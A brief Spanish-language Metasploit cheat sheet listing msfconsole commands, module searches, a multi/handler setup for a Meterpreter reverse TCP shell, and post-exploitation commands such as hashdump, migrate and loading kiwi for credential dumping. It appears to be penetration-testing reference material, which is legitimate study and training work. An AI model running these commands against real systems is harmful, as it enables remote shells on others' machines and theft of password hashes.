# metasploit Cheatsheet

## Inicio rápido
```bash
msfconsole -q            # Sin banner
msfconsole -r script.rc  # Ejecutar resource
```

## Búsqueda
```bash
search type:exploit name:ms17
search platform:windows rank:excellent
search cve:2024- type:exploit
```

## Módulos
```bash
use exploit/multi/handler
use auxiliary/scanner/http/dir_scanner
use post/multi/manage/shell_to_meterpreter
```

## Handler
```bash
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST tun0
set LPORT 4444
set ExitOnSession false
exploit -j -z
```

## Meterpreter
```bash
sysinfo
getuid
ps
migrate <pid>
hashdump
screenshot
load kiwi
```

## Resource scripts
```bash
# Crear script.rc con comandos y ejecutar:
msfconsole -r script.rc
```
